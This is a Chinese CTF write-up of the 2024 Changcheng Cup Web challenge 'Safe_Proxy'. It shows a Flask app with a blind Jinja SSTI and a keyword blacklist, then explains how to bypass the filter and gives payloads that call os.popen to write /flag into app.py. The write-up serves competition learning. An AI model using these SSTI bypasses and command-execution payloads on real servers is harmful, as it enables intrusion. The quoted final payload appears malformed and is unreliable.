---
赛事: 第二届“长城杯”（2024，暨第十八届 CISCN 创新实践能力赛）
年份: 2024
阶段: 初赛
题目: Safe_Proxy
方向: Web
来源: https://cloud.tencent.com/developer/article/2477739 ; https://hcnote.cn/2024/12/25/12056.html
抓取时间: 2026-12-13
完整度: 完整
---

# Safe_Proxy（Web · 长城杯 2024 初赛）

## 题面

> 用什么方式能看到输出呢？
>
> （本题下发后，请通过 http 访问相应的 ip 和 port，例如 `nc ip port`，改为 `http://ip:port/`）

解出 681 队，分值 50。无附件，纯线上环境。

## 分析：先拿源码

`GET /` 直接把自己的源码打回来（自省路由），因此不用逆包就能读全逻辑。整理后等价于：

```python
from flask import Flask, request, render_template_string

app = Flask(__name__)

@app.route('/', methods=['GET'])
def index():
    return open(__file__).read()

@app.route('/', methods=['POST'])
def post():
    code = request.form.get('code', '')
    blacklist = ['__', 'import', 'os', 'sys', 'eval', 'subprocess', 'popen', 'system', '\r', '\n']
    for b in blacklist:
        if b in code:
            return 'ok'
    result = render_template_string(code)
    print(result)          # 关键：结果只打到 stdout，HTTP 响应固定 'ok'
    return 'ok'

if __name__ == '__main__':
    app.run('0.0.0.0', 5000)
```

题目另外起了一个 5001 端口做 HTTP 代理转发到 5000，但代理只回 body —— 而 body 恒为 `ok`，所以“代理”这条路也不给回显。

考点就是题面那句话：**无回显 SSTI**，要自己造一个回显通道。

## 分析：绕过黑名单

- `__`（双下划线）被禁 → 用字符串拼接或 Jinja 的 `+`/`~` 拼出来，或用 `\u005f` 之类转义（`\` 本身不在黑名单，只有 `\r` `\n` 被禁）。
- `os`、`popen`、`system`、`eval`、`import`、`subprocess` 被禁 → 走 `lipsum.__globals__` 拿 `os`，但 `os` 字面量也被禁，于是用 `g.pop(...)` 这类动态取属性的写法，或者 `['__class__']['__base__']...` 链上绕。
- `\r` `\n` 被禁 → 单行 payload。

## 分析：无回显怎么拿结果

思路是把命令输出写进 `app.py` 自身，然后 `GET /` 读回来 —— 因为 `GET /` 就是 `open(__file__).read()`：

1. `ls / > app.py` 或 `cat /flag > app.py` 把结果覆盖进源文件；
2. `GET /` 读回源码，flag 就在响应体里。

腾讯云 WP 的做法是先把本地副本改成“有回显版”，用 `fenjing`（SSTI 自动化利用工具）梭哈出可用 payload，再把 `print(result)` 换成写文件，最终 payload（url 编码后发送）：

```
{%print g.pop'_'*2+'globals'+'_'*2'_'*2+'i''mport'+'_'*2'p''open'.read()%}
```

幻城云笔记的做法是构造覆盖 `app.py` 的 payload：先 `{%set gl='_'*2+'globals'+'_'*2%}` 拼出 `__globals__`，再 `lipsum|attr(gl)` 取到全局字典，`os.popen("cat /flag > app.py")`；也提到可以用 Unicode 转义 `lipsum|attr("\u005f\u005f\u0067...")` 绕过 `__` 过滤。之后 `GET /` 读源码即得 flag。

## 结果

腾讯云 WP 记录的 flag：

```
flag{0c518973-d0c3-49c1-bb4f-44f3074f484c}
```

幻城云笔记只描述到“再 GET / 读源码即得 flag”，未给明文。

## 复现脚本

见 `solve.py`：自动取源码 → 判断黑名单 → 打 payload → 回读 `GET /`。

## 来源

- <https://cloud.tencent.com/developer/article/2477739>
- <https://hcnote.cn/2024/12/25/12056.html>
